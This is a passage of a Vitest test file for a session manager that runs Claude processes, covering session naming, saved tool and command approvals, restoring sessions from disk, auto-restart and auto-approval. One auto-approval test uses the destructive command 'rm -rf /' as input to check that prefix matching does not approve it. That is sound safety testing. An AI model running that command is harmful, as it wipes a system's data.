      mockSpawn.mockReset()
    })

    it('schedules naming with short delay for unnamed sessions', async () => {
      vi.useFakeTimers()
      mockCliNaming('Fix Login Bug')
      const s = sm.create('hub:abc', '/tmp')
      s._lastUserInput = 'fix login'
      s._namingAttempts = 1
      s.outputHistory.push({ type: 'output', data: 'Fixing.' })

      sm.retrySessionNamingOnInteraction(s.id)
      expect(s._namingTimer).toBeDefined()

      await vi.advanceTimersByTimeAsync(5_000)
      await flushMicrotasks()
      expect(mockSpawn).toHaveBeenCalled()
      expect(s.name).toBe('Fix Login Bug')
      vi.useRealTimers()
    })

    it('skips if naming timer already pending', () => {
      vi.useFakeTimers()
      const s = sm.create('hub:abc', '/tmp')
      s._lastUserInput = 'fix login'
      s.outputHistory.push({ type: 'output', data: 'Fixing.' })

      sm.scheduleSessionNaming(s.id)
      const originalTimer = s._namingTimer

      sm.retrySessionNamingOnInteraction(s.id)
      expect(s._namingTimer).toBe(originalTimer)
      vi.useRealTimers()
    })

    it('skips if max attempts reached', () => {
      vi.useFakeTimers()
      const s = sm.create('hub:abc', '/tmp')
      s._lastUserInput = 'fix login'
      s._namingAttempts = 5

      sm.retrySessionNamingOnInteraction(s.id)
      expect(s._namingTimer).toBeUndefined()
      vi.useRealTimers()
    })

    it('skips for non-hub: sessions', () => {
      vi.useFakeTimers()
      const s = sm.create('Custom Name', '/tmp')

      sm.retrySessionNamingOnInteraction(s.id)
      expect(s._namingTimer).toBeUndefined()
      vi.useRealTimers()
    })
  })

  describe('getApprovals()', () => {
    it('returns empty arrays for unknown workingDir', () => {
      const result = sm.approvalManager.getApprovals('/unknown/path')
      expect(result).toEqual({ tools: [], commands: [], patterns: [] })
    })

    it('returns sorted tools and commands', () => {
      // Use addRepoApproval (private) to set up approvals
      ;sm.approvalManager.addRepoApproval('/tmp/repo', { tool: 'Write' })
      ;sm.approvalManager.addRepoApproval('/tmp/repo', { tool: 'Edit' })
      ;sm.approvalManager.addRepoApproval('/tmp/repo', { tool: 'Bash' })
      ;sm.approvalManager.addRepoApproval('/tmp/repo', { command: 'npm test' })
      ;sm.approvalManager.addRepoApproval('/tmp/repo', { command: 'git status' })

      const result = sm.approvalManager.getApprovals('/tmp/repo')
      expect(result.tools).toEqual(['Bash', 'Edit', 'Write'])
      expect(result.commands).toEqual(['git status', 'npm test'])
    })
  })

  describe('removeApproval()', () => {
    it('returns invalid when no tool or command provided', () => {
      expect(sm.approvalManager.removeApproval('/tmp', {})).toBe('invalid')
    })

    it('returns invalid when tool and command are empty strings', () => {
      expect(sm.approvalManager.removeApproval('/tmp', { tool: '', command: '' })).toBe('invalid')
    })

    it('returns invalid when tool and command are whitespace', () => {
      expect(sm.approvalManager.removeApproval('/tmp', { tool: '  ', command: '  ' })).toBe('invalid')
    })

    it('returns false when no entry exists for workingDir', () => {
      expect(sm.approvalManager.removeApproval('/unknown', { tool: 'Write' })).toBe(false)
    })

    it('removes a tool and returns true', () => {
      ;sm.approvalManager.addRepoApproval('/tmp/repo', { tool: 'Write' })
      ;sm.approvalManager.addRepoApproval('/tmp/repo', { tool: 'Edit' })

      const result = sm.approvalManager.removeApproval('/tmp/repo', { tool: 'Write' })
      expect(result).toBe(true)

      const approvals = sm.approvalManager.getApprovals('/tmp/repo')
      expect(approvals.tools).not.toContain('Write')
      expect(approvals.tools).toContain('Edit')
    })

    it('removes a command and returns true', () => {
      ;sm.approvalManager.addRepoApproval('/tmp/repo', { command: 'npm test' })
      ;sm.approvalManager.addRepoApproval('/tmp/repo', { command: 'git status' })

      const result = sm.approvalManager.removeApproval('/tmp/repo', { command: 'npm test' })
      expect(result).toBe(true)

      const approvals = sm.approvalManager.getApprovals('/tmp/repo')
      expect(approvals.commands).not.toContain('npm test')
      expect(approvals.commands).toContain('git status')
    })

    it('returns false when tool does not exist in approvals', () => {
      ;sm.approvalManager.addRepoApproval('/tmp/repo', { tool: 'Write' })

      const result = sm.approvalManager.removeApproval('/tmp/repo', { tool: 'NonExistent' })
      expect(result).toBe(false)
    })

    it('persists to disk by default', () => {
      const mockedWriteFileSync = vi.mocked(writeFileSync)
      ;sm.approvalManager.addRepoApproval('/tmp/repo', { tool: 'Write' })

      // Flush any debounced persist from addRepoApproval
      vi.useFakeTimers()
      vi.advanceTimersByTime(3000)
      vi.useRealTimers()

      const callsBefore = mockedWriteFileSync.mock.calls.length
      sm.approvalManager.removeApproval('/tmp/repo', { tool: 'Write' })

      // persistRepoApprovals is called synchronously (not debounced) for removeApproval
      const callsAfter = mockedWriteFileSync.mock.calls.length
      expect(callsAfter).toBeGreaterThan(callsBefore)
    })

    it('skipPersist prevents persist call', () => {
      const mockedWriteFileSync = vi.mocked(writeFileSync)
      ;sm.approvalManager.addRepoApproval('/tmp/repo', { tool: 'Write' })

      // Flush debounced persist
      vi.useFakeTimers()
      vi.advanceTimersByTime(3000)
      vi.useRealTimers()

      const callsBefore = mockedWriteFileSync.mock.calls.length
      sm.approvalManager.removeApproval('/tmp/repo', { tool: 'Write' }, true)

      expect(mockedWriteFileSync.mock.calls.length).toBe(callsBefore)
    })
  })

  describe('completeInProgressTasks()', () => {
    it('marks in_progress tasks as completed during shutdown', () => {
      const s = sm.create('test', '/tmp')
      const cp = fakeClaudeProcess(true)
      s.claudeProcess = cp

      // Add a todo_update with in_progress tasks
      sm.addToHistory(s, {
        type: 'todo_update',
        tasks: [
          { id: '1', content: 'Task 1', status: 'completed' },
          { id: '2', content: 'Task 2', status: 'in_progress' },
          { id: '3', content: 'Task 3', status: 'pending' },
        ],
      } as any)

      const historyBefore = s.outputHistory.length

      sm.shutdown()

      // A new todo_update should have been appended
      expect(s.outputHistory.length).toBe(historyBefore + 1)
      const lastMsg = s.outputHistory[s.outputHistory.length - 1] as any
      expect(lastMsg.type).toBe('todo_update')
      // The in_progress task should be completed
      const task2 = lastMsg.tasks.find((t: any) => t.id === '2')
      expect(task2.status).toBe('completed')
      // Other tasks should remain unchanged
      const task1 = lastMsg.tasks.find((t: any) => t.id === '1')
      expect(task1.status).toBe('completed')
      const task3 = lastMsg.tasks.find((t: any) => t.id === '3')
      expect(task3.status).toBe('pending')
    })

    it('does not append todo_update if no in_progress tasks', () => {
      const s = sm.create('test', '/tmp')
      const cp = fakeClaudeProcess(true)
      s.claudeProcess = cp

      sm.addToHistory(s, {
        type: 'todo_update',
        tasks: [
          { id: '1', content: 'Task 1', status: 'completed' },
        ],
      } as any)

      const historyBefore = s.outputHistory.length

      sm.shutdown()

      // No extra todo_update appended
      expect(s.outputHistory.length).toBe(historyBefore)
    })

    it('skips sessions with inactive claude process', () => {
      const s = sm.create('test', '/tmp')
      const cp = fakeClaudeProcess(false) // not alive
      s.claudeProcess = cp

      sm.addToHistory(s, {
        type: 'todo_update',
        tasks: [
          { id: '1', content: 'Task 1', status: 'in_progress' },
        ],
      } as any)

      const historyBefore = s.outputHistory.length

      sm.shutdown()

      // completeInProgressTasks is only called for alive processes
      expect(s.outputHistory.length).toBe(historyBefore)
    })

    it('finds last todo_update when other messages follow', () => {
      const s = sm.create('test', '/tmp')
      const cp = fakeClaudeProcess(true)
      s.claudeProcess = cp

      sm.addToHistory(s, {
        type: 'todo_update',
        tasks: [
          { id: '1', content: 'Task 1', status: 'in_progress' },
        ],
      } as any)
      // Add some messages after the todo_update
      sm.addToHistory(s, { type: 'output', data: 'some output' } as any)
      sm.addToHistory(s, { type: 'result' } as any)

      sm.shutdown()

      // Should still find and complete the earlier todo_update
      const lastMsg = s.outputHistory[s.outputHistory.length - 1] as any
      expect(lastMsg.type).toBe('todo_update')
      expect(lastMsg.tasks[0].status).toBe('completed')
    })
  })

  describe('restoreFromDisk() with actual data', () => {
    it('restores sessions with all fields from JSON', () => {
      const mockedExistsSync = vi.mocked(existsSync)
      const mockedReadFileSync = vi.mocked(readFileSync)

      const sessionData = [
        {
          id: 'restored-1',
          name: 'Restored Session',
          workingDir: '/tmp/restored',
          groupDir: '/tmp/group',
          created: '2025-01-01T00:00:00.000Z',
          source: 'webhook',
          claudeSessionId: 'claude-sess-abc',
          wasActive: true,
          outputHistory: [
            { type: 'user_echo', text: 'hello' },
            { type: 'output', data: 'hi there' },
          ],
        },
      ]

      mockedExistsSync.mockImplementation((p) => {
        if (String(p).includes('sessions.json')) return true
        return false
      })
      mockedReadFileSync.mockReturnValue(JSON.stringify(sessionData))

      const sm2 = new SessionManager()
      const restored = sm2.get('restored-1')

      expect(restored).toBeDefined()
      expect(restored!.name).toBe('Restored Session')
      expect(restored!.workingDir).toBe('/tmp/restored')
      expect(restored!.groupDir).toBe('/tmp/group')
      expect(restored!.created).toBe('2025-01-01T00:00:00.000Z')
      expect(restored!.source).toBe('webhook')
      expect(restored!.claudeSessionId).toBe('claude-sess-abc')
      expect(restored!._wasActiveBeforeRestart).toBe(true)
      expect(restored!.outputHistory).toHaveLength(2)
      expect(restored!.claudeProcess).toBeNull()
      expect(restored!.clients.size).toBe(0)
      expect(restored!.restartCount).toBe(0)
      expect(restored!._turnCount).toBe(99) // restored sessions get 99

      // Reset mocks
      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
      mockedReadFileSync.mockReturnValue('[]')
    })

    it('defaults source to manual when not present', () => {
      const mockedExistsSync = vi.mocked(existsSync)
      const mockedReadFileSync = vi.mocked(readFileSync)

      const sessionData = [{
        id: 'no-source',
        name: 'No Source',
        workingDir: '/tmp',
        created: '2025-01-01T00:00:00.000Z',
        claudeSessionId: null,
        outputHistory: [],
      }]

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? true : false)
      mockedReadFileSync.mockReturnValue(JSON.stringify(sessionData))

      const sm2 = new SessionManager()
      const restored = sm2.get('no-source')

      expect(restored!.source).toBe('manual')

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
      mockedReadFileSync.mockReturnValue('[]')
    })

    it('handles malformed JSON gracefully', () => {
      const mockedExistsSync = vi.mocked(existsSync)
      const mockedReadFileSync = vi.mocked(readFileSync)

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? true : false)
      mockedReadFileSync.mockReturnValue('not valid json{{{')

      // Should not throw
      const sm2 = new SessionManager()
      expect(sm2.list()).toHaveLength(0)

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
      mockedReadFileSync.mockReturnValue('[]')
    })
  })

  describe('restoreRepoApprovalsFromDisk()', () => {
    it('restores repo approvals from JSON', () => {
      const mockedExistsSync = vi.mocked(existsSync)
      const mockedReadFileSync = vi.mocked(readFileSync)

      const approvalData = {
        '/tmp/repo-a': {
          tools: ['Write', 'Edit'],
          commands: ['npm test', 'git status'],
        },
        '/tmp/repo-b': {
          tools: ['Bash'],
        },
      }

      mockedExistsSync.mockImplementation((p) => {
        const path = String(p)
        if (path.includes('repo-approvals.json')) return true
        if (path.includes('sessions.json')) return false
        return false
      })
      mockedReadFileSync.mockReturnValue(JSON.stringify(approvalData))

      const sm2 = new SessionManager()

      const approvalsA = sm2.approvalManager.getApprovals('/tmp/repo-a')
      expect(approvalsA.tools).toEqual(['Edit', 'Write'])
      expect(approvalsA.commands).toEqual(['git status', 'npm test'])

      const approvalsB = sm2.approvalManager.getApprovals('/tmp/repo-b')
      expect(approvalsB.tools).toEqual(['Bash'])
      expect(approvalsB.commands).toEqual([])

      // Reset mocks
      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
      mockedReadFileSync.mockReturnValue('[]')
    })

    it('does nothing when file does not exist', () => {
      const mockedExistsSync = vi.mocked(existsSync)

      mockedExistsSync.mockImplementation(() => false)

      const sm2 = new SessionManager()
      expect(sm2.approvalManager.getApprovals('/any')).toEqual({ tools: [], commands: [], patterns: [] })

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
    })
  })

  describe('restoreActiveSessions()', () => {
    beforeEach(() => {
      vi.useFakeTimers()
    })

    afterEach(() => {
      vi.useRealTimers()
    })

    it('leaves Joe startup to the orchestrator manager and its saved harness choice', () => {
      const joe = sm.create('Joe', '/tmp', { source: 'orchestrator' })
      joe._wasActiveBeforeRestart = true
      joe.claudeSessionId = 'legacy-claude-session'
      const start = vi.spyOn(sm, 'startClaude').mockReturnValue(true)
      sm.restoreActiveSessions()
      vi.advanceTimersByTime(2000)
      expect(start).not.toHaveBeenCalled()
    })

    it('auto-restarts sessions that were active and have claudeSessionId', () => {
      const mockedExistsSync = vi.mocked(existsSync)
      const mockedReadFileSync = vi.mocked(readFileSync)

      const sessionData = [
        {
          id: 'active-1',
          name: 'Active Session',
          workingDir: '/tmp/active',
          created: '2025-01-01T00:00:00.000Z',
          claudeSessionId: 'claude-abc',
          wasActive: true,
          outputHistory: [],
        },
        {
          id: 'inactive-1',
          name: 'Inactive Session',
          workingDir: '/tmp/inactive',
          created: '2025-01-01T00:00:00.000Z',
          claudeSessionId: null,
          wasActive: false,
          outputHistory: [],
        },
      ]

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? true : false)
      mockedReadFileSync.mockReturnValue(JSON.stringify(sessionData))

      const sm2 = new SessionManager()

      // Mock startClaude to prevent actual process spawning
      const startClaudeSpy = vi.spyOn(sm2, 'startClaude').mockReturnValue(true)

      sm2.restoreActiveSessions()

      // First session gets started at t=0
      vi.advanceTimersByTime(0)
      expect(startClaudeSpy).toHaveBeenCalledWith('active-1')

      // inactive-1 should never be started (no claudeSessionId)
      vi.advanceTimersByTime(5000)
      expect(startClaudeSpy).not.toHaveBeenCalledWith('inactive-1')
      expect(startClaudeSpy).toHaveBeenCalledTimes(1)

      startClaudeSpy.mockRestore()
      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
      mockedReadFileSync.mockReturnValue('[]')
    })

    it('skips sessions without claudeSessionId even if wasActive', () => {
      const mockedExistsSync = vi.mocked(existsSync)
      const mockedReadFileSync = vi.mocked(readFileSync)

      const sessionData = [{
        id: 'no-claude-id',
        name: 'No Claude ID',
        workingDir: '/tmp',
        created: '2025-01-01T00:00:00.000Z',
        claudeSessionId: null,
        wasActive: true,
        outputHistory: [],
      }]

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? true : false)
      mockedReadFileSync.mockReturnValue(JSON.stringify(sessionData))

      const sm2 = new SessionManager()
      const startClaudeSpy = vi.spyOn(sm2, 'startClaude').mockReturnValue(true)

      sm2.restoreActiveSessions()

      vi.advanceTimersByTime(5000)
      expect(startClaudeSpy).not.toHaveBeenCalled()

      startClaudeSpy.mockRestore()
      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
      mockedReadFileSync.mockReturnValue('[]')
    })

    it('does nothing when no sessions to restore', () => {
      // sm has no sessions with _wasActiveBeforeRestart
      sm.create('test', '/tmp')

      // Should not throw
      sm.restoreActiveSessions()
    })

    it('broadcasts system_message for restored sessions', () => {
      const mockedExistsSync = vi.mocked(existsSync)
      const mockedReadFileSync = vi.mocked(readFileSync)

      const sessionData = [{
        id: 'restore-msg',
        name: 'Restore Msg',
        workingDir: '/tmp',
        created: '2025-01-01T00:00:00.000Z',
        claudeSessionId: 'claude-xyz',
        wasActive: true,
        outputHistory: [],
      }]

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? true : false)
      mockedReadFileSync.mockReturnValue(JSON.stringify(sessionData))

      const sm2 = new SessionManager()
      vi.spyOn(sm2, 'startClaude').mockReturnValue(true)

      // Join a client to see broadcasts
      const ws = fakeWs()
      sm2.join('restore-msg', ws)

      sm2.restoreActiveSessions()

      vi.advanceTimersByTime(0)

      expect(ws.send).toHaveBeenCalled()
      const messages = ws.send.mock.calls.map((c: any) => JSON.parse(c[0]))
      const restoreMsg = messages.find((m: any) => m.type === 'system_message' && m.subtype === 'restart')
      expect(restoreMsg).toBeDefined()
      expect(restoreMsg.text).toContain('auto-restored')

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
      mockedReadFileSync.mockReturnValue('[]')
    })

    it('clears _wasActiveBeforeRestart flag after restore', () => {
      const mockedExistsSync = vi.mocked(existsSync)
      const mockedReadFileSync = vi.mocked(readFileSync)

      const sessionData = [{
        id: 'clear-flag',
        name: 'Clear Flag',
        workingDir: '/tmp',
        created: '2025-01-01T00:00:00.000Z',
        claudeSessionId: 'claude-123',
        wasActive: true,
        outputHistory: [],
      }]

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? true : false)
      mockedReadFileSync.mockReturnValue(JSON.stringify(sessionData))

      const sm2 = new SessionManager()
      vi.spyOn(sm2, 'startClaude').mockReturnValue(true)

      sm2.restoreActiveSessions()
      vi.advanceTimersByTime(0)

      const session = sm2.get('clear-flag')
      expect(session!._wasActiveBeforeRestart).toBe(false)

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
      mockedReadFileSync.mockReturnValue('[]')
    })

    it('staggers multiple session restarts by 1 second each', () => {
      const mockedExistsSync = vi.mocked(existsSync)
      const mockedReadFileSync = vi.mocked(readFileSync)

      const sessionData = [
        { id: 'stagger-1', name: 'S1', workingDir: '/tmp', created: '2025-01-01T00:00:00.000Z', claudeSessionId: 'c1', wasActive: true, outputHistory: [] },
        { id: 'stagger-2', name: 'S2', workingDir: '/tmp', created: '2025-01-01T00:00:00.000Z', claudeSessionId: 'c2', wasActive: true, outputHistory: [] },
        { id: 'stagger-3', name: 'S3', workingDir: '/tmp', created: '2025-01-01T00:00:00.000Z', claudeSessionId: 'c3', wasActive: true, outputHistory: [] },
      ]

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? true : false)
      mockedReadFileSync.mockReturnValue(JSON.stringify(sessionData))

      const sm2 = new SessionManager()
      const startClaudeSpy = vi.spyOn(sm2, 'startClaude').mockReturnValue(true)

      sm2.restoreActiveSessions()

      // At t=0, first session starts
      vi.advanceTimersByTime(0)
      expect(startClaudeSpy).toHaveBeenCalledTimes(1)
      expect(startClaudeSpy).toHaveBeenCalledWith('stagger-1')

      // At t=1000, second session starts
      vi.advanceTimersByTime(1000)
      expect(startClaudeSpy).toHaveBeenCalledTimes(2)
      expect(startClaudeSpy).toHaveBeenCalledWith('stagger-2')

      // At t=2000, third session starts
      vi.advanceTimersByTime(1000)
      expect(startClaudeSpy).toHaveBeenCalledTimes(3)
      expect(startClaudeSpy).toHaveBeenCalledWith('stagger-3')

      startClaudeSpy.mockRestore()
      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
      mockedReadFileSync.mockReturnValue('[]')
    })
  })

  describe('onSessionExit()', () => {
    it('registers exit listener', () => {
      const listener = vi.fn()
      sm.onSessionExit(listener)

      // The listener should be stored (we can verify by accessing private _exitListeners)
      expect((sm as any)._exitListeners).toContain(listener)
    })

    it('accumulates multiple listeners', () => {
      const listener1 = vi.fn()
      const listener2 = vi.fn()
      sm.onSessionExit(listener1)
      sm.onSessionExit(listener2)

      expect((sm as any)._exitListeners).toHaveLength(2)
    })
  })

  describe('onSessionStopped()', () => {
    it.each([
      ['stopped', (id: string) => sm.stopSession(id)],
      ['archived', (id: string) => sm.archiveSession(id)],
      ['deleted', (id: string) => sm.delete(id)],
    ] as const)('fires with reason %s', (reason, act) => {
      const s = sm.create('stop-test', '/tmp')
      const listener = vi.fn()
      sm.onSessionStopped(listener)

      act(s.id)

      expect(listener).toHaveBeenCalledWith(s.id, reason)
    })

    it('does not fire for internal process stops', () => {
      const s = sm.create('stop-test', '/tmp')
      const listener = vi.fn()
      sm.onSessionStopped(listener)

      sm.stopClaude(s.id)

      expect(listener).not.toHaveBeenCalled()
    })

    it('unsubscribes', () => {
      const s = sm.create('stop-test', '/tmp')
      const listener = vi.fn()
      sm.onSessionStopped(listener)()
      sm.stopSession(s.id)
      expect(listener).not.toHaveBeenCalled()
    })
  })

  describe('broadcast() back-pressure', () => {
    it('drops message when client buffer exceeds 1MB', () => {
      const s = sm.create('bp-test', '/tmp')
      const overloaded = fakeWs()
      overloaded.bufferedAmount = 2_000_000
      const normal = fakeWs()
      sm.join(s.id, overloaded)
      sm.join(s.id, normal)
      sm.broadcast(sm.get(s.id)!, { type: 'result' } as any)
      expect(overloaded.send).not.toHaveBeenCalled()
      expect(normal.send).toHaveBeenCalled()
    })

    it('skips clients that are not OPEN', () => {
      const s = sm.create('closed-test', '/tmp')
      const closed = fakeWs(false)
      sm.join(s.id, closed)
      sm.broadcast(sm.get(s.id)!, { type: 'result' } as any)
      expect(closed.send).not.toHaveBeenCalled()
    })
  })

  describe('restoreRepoApprovalsFromDisk() error handling', () => {
    it('handles corrupted JSON gracefully', () => {
      const mockedExistsSync = vi.mocked(existsSync)
      const mockedReadFileSync = vi.mocked(readFileSync)
      const consoleSpy = vi.spyOn(console, 'error').mockImplementation(() => {})

      mockedExistsSync.mockImplementation((p) => String(p).includes('repo-approvals.json') ? true : false)
      mockedReadFileSync.mockImplementation((p) => {
        if (String(p).includes('repo-approvals.json')) return '{invalid json'
        return '[]'
      })

      // Should not throw - constructor parses the corrupted JSON
      expect(() => new SessionManager()).not.toThrow()
      expect(consoleSpy).toHaveBeenCalledWith(expect.stringContaining('Failed to restore repo approvals'), expect.any(Error))

      consoleSpy.mockRestore()
      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
      mockedReadFileSync.mockReturnValue('[]')
    })
  })

  describe('restoreActiveSessions() continuation message', () => {
    it('skips continuation message when claudeSessionId exists (--resume handles context)', () => {
      vi.useFakeTimers()
      const mockedExistsSync = vi.mocked(existsSync)
      const mockedReadFileSync = vi.mocked(readFileSync)

      const sessionData = [{
        id: 'continue-test',
        name: 'Continue Test',
        workingDir: '/tmp',
        created: '2025-01-01T00:00:00.000Z',
        claudeSessionId: 'claude-continue',
        wasActive: true,
        outputHistory: [],
      }]

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? true : false)
      mockedReadFileSync.mockReturnValue(JSON.stringify(sessionData))

      const sm2 = new SessionManager()

      const fakeCp = {
        ...fakeClaudeProcess(),
        once: vi.fn(),
      }

      vi.spyOn(sm2, 'startClaude').mockImplementation((id) => {
        const session = sm2.get(id)
        if (session) (session as any).claudeProcess = fakeCp
        return true
      })

      sm2.restoreActiveSessions()
      vi.advanceTimersByTime(0)

      // When claudeSessionId exists, --resume picks up full context from the
      // JSONL automatically — no system_init listener or continuation message needed.
      expect(fakeCp.once).not.toHaveBeenCalledWith('system_init', expect.any(Function))

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
      mockedReadFileSync.mockReturnValue('[]')
      vi.useRealTimers()
    })

    it('skips sessions without claudeSessionId during restore', () => {
      vi.useFakeTimers()
      const mockedExistsSync = vi.mocked(existsSync)
      const mockedReadFileSync = vi.mocked(readFileSync)

      const sessionData = [{
        id: 'no-claude-id-test',
        name: 'No Claude ID',
        workingDir: '/tmp',
        created: '2025-01-01T00:00:00.000Z',
        claudeSessionId: null,
        wasActive: true,
        outputHistory: [],
      }]

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? true : false)
      mockedReadFileSync.mockReturnValue(JSON.stringify(sessionData))

      const sm2 = new SessionManager()
      const startSpy = vi.spyOn(sm2, 'startClaude')

      sm2.restoreActiveSessions()
      vi.advanceTimersByTime(0)

      // Sessions without claudeSessionId are not restored (nothing to --resume)
      expect(startSpy).not.toHaveBeenCalled()

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
      mockedReadFileSync.mockReturnValue('[]')
      vi.useRealTimers()
    })

    it('skips already-running sessions during restore', () => {
      vi.useFakeTimers()
      const mockedExistsSync = vi.mocked(existsSync)
      const mockedReadFileSync = vi.mocked(readFileSync)

      const sessionData = [{
        id: 'already-running',
        name: 'Already Running',
        workingDir: '/tmp',
        created: '2025-01-01T00:00:00.000Z',
        claudeSessionId: 'claude-running',
        wasActive: true,
        outputHistory: [],
      }]

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? true : false)
      mockedReadFileSync.mockReturnValue(JSON.stringify(sessionData))

      const sm2 = new SessionManager()

      // Pre-assign a running ClaudeProcess
      const session = sm2.get('already-running')!
      ;(session as any).claudeProcess = fakeClaudeProcess(true)

      const startClaudeSpy = vi.spyOn(sm2, 'startClaude').mockReturnValue(true)

      sm2.restoreActiveSessions()
      vi.advanceTimersByTime(0)

      // Should not start Claude since it's already alive
      expect(startClaudeSpy).not.toHaveBeenCalled()

      startClaudeSpy.mockRestore()
      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
      mockedReadFileSync.mockReturnValue('[]')
      vi.useRealTimers()
    })
  })

  describe('handleClaudeExit behavior', () => {
    it('stops auto-restart when _stoppedByUser is set', () => {
      vi.useFakeTimers()
      const s = sm.create('stopped-user', '/tmp')
      const session = sm.get(s.id)!

      // Simulate that Claude was running and user stopped it
      ;(session as any)._stoppedByUser = true
      const cp = fakeClaudeProcess()
      ;(session as any).claudeProcess = cp

      const ws = fakeWs()
      sm.join(s.id, ws)

      // Trigger exit with the SAME process ref (not a stale one)
      ;(sm as any).handleClaudeExit(cp, session, s.id, 1, null)

      // Should broadcast exit, not restart
      const messages = ws.send.mock.calls.map((c: any) => JSON.parse(c[0]))
      const exitMsg = messages.find((m: any) => m.type === 'system_message' && m.subtype === 'exit')
      expect(exitMsg).toBeDefined()
      expect(exitMsg.text).toContain('code=1')

      // Should NOT broadcast restart message
      const restartMsg = messages.find((m: any) => m.subtype === 'restart')
      expect(restartMsg).toBeUndefined()
      vi.useRealTimers()
    })

    it('preserves claudeSessionId on restart so --resume can continue the session', () => {
      vi.useFakeTimers()
      const s = sm.create('stale-id', '/tmp')
      const session = sm.get(s.id)!
      ;(session as any).claudeSessionId = 'stale-session'
      ;(session as any).restartCount = 0
      ;(session as any).lastRestartAt = null

      ;(sm as any).handleClaudeExit(fakeClaudeProcess(false), session, s.id, 1, null)

      expect(session.claudeSessionId).toBe('stale-session')
      vi.useRealTimers()
    })

    it('resets restart count after cooldown period', () => {
      vi.useFakeTimers()
      const s = sm.create('cooldown-test', '/tmp')
      const session = sm.get(s.id)!
      ;(session as any).restartCount = 2
      ;(session as any).lastRestartAt = Date.now() - 600_000 // 10 minutes ago (> 5 min cooldown)

      ;(sm as any).handleClaudeExit(fakeClaudeProcess(false), session, s.id, 0, null)

      // restartCount should have been reset to 0 before incrementing to 1
      expect((session as any).restartCount).toBe(1)
      vi.useRealTimers()
    })

    it('broadcasts error when all restart attempts exhausted', () => {
      vi.useFakeTimers()
      const s = sm.create('exhausted-test', '/tmp')
      const session = sm.get(s.id)!
      ;(session as any).restartCount = 5 // MAX_RESTARTS is 5
      ;(session as any).lastRestartAt = Date.now()

      const ws = fakeWs()
      sm.join(s.id, ws)

      ;(sm as any).handleClaudeExit(fakeClaudeProcess(false), session, s.id, 1, null)

      const messages = ws.send.mock.calls.map((c: any) => JSON.parse(c[0]))
      const errorMsg = messages.find((m: any) => m.subtype === 'error')
      expect(errorMsg).toBeDefined()
      expect(errorMsg.text).toContain('Auto-restart disabled')
      vi.useRealTimers()
    })

    it('notifies exit listeners with willRestart=true on auto-restart', () => {
      vi.useFakeTimers()
      const listener = vi.fn()
      sm.onSessionExit(listener)

      const s = sm.create('listener-test', '/tmp')
      const session = sm.get(s.id)!
      ;(session as any).restartCount = 0

      ;(sm as any).handleClaudeExit(fakeClaudeProcess(false), session, s.id, 1, 'SIGTERM')

      expect(listener).toHaveBeenCalledWith(s.id, 1, 'SIGTERM', true)
      vi.useRealTimers()
    })

    it('notifies exit listeners with willRestart=false when stopped by user', () => {
      const listener = vi.fn()
      sm.onSessionExit(listener)

      const s = sm.create('listener-stopped', '/tmp')
      const session = sm.get(s.id)!
      ;(session as any)._stoppedByUser = true

      ;(sm as any).handleClaudeExit(fakeClaudeProcess(false), session, s.id, 0, null)

      expect(listener).toHaveBeenCalledWith(s.id, 0, null, false)
    })
  })

  describe('checkAutoApproval()', () => {
    it('approves a tool that was explicitly saved', () => {
      sm.create('auto-approve-test', '/tmp/repo-a')
      // Directly add a tool approval via the private method
      ;sm.approvalManager.addRepoApproval('/tmp/repo-a', { tool: 'Read' })

      expect(sm.approvalManager.checkAutoApproval('/tmp/repo-a', 'Read', {})).toBe(true)
    })

    it('does not approve an unknown tool', () => {
      sm.create('auto-approve-test', '/tmp/repo-b')
      expect(sm.approvalManager.checkAutoApproval('/tmp/repo-b', 'Write', {})).toBe(false)
    })

    it('approves an exact Bash command match', () => {
      ;sm.approvalManager.addRepoApproval('/tmp/repo-c', { command: 'npm test' })

      expect(sm.approvalManager.checkAutoApproval('/tmp/repo-c', 'Bash', { command: 'npm test' })).toBe(true)
      expect(sm.approvalManager.checkAutoApproval('/tmp/repo-c', 'Bash', { command: 'npm run build' })).toBe(false)
    })

    it('approves safe prefix commands when any same-prefix command was approved', () => {
      // Approve "git diff HEAD" — should also approve "git diff --staged"
      ;sm.approvalManager.addRepoApproval('/tmp/repo-d', { command: 'git diff HEAD' })

      expect(sm.approvalManager.checkAutoApproval('/tmp/repo-d', 'Bash', { command: 'git diff --staged' })).toBe(true)
      expect(sm.approvalManager.checkAutoApproval('/tmp/repo-d', 'Bash', { command: 'git log --oneline' })).toBe(false)
    })

    it('does not use prefix matching for dangerous commands', () => {
      // Approve "rm /tmp/x" — should NOT approve "rm -rf /"
      ;sm.approvalManager.addRepoApproval('/tmp/repo-e', { command: 'rm /tmp/x' })

      expect(sm.approvalManager.checkAutoApproval('/tmp/repo-e', 'Bash', { command: 'rm /tmp/x' })).toBe(true)
      expect(sm.approvalManager.checkAutoApproval('/tmp/repo-e', 'Bash', { command: 'rm -rf /' })).toBe(false)
    })

    it('approves commands matching a stored pattern', () => {
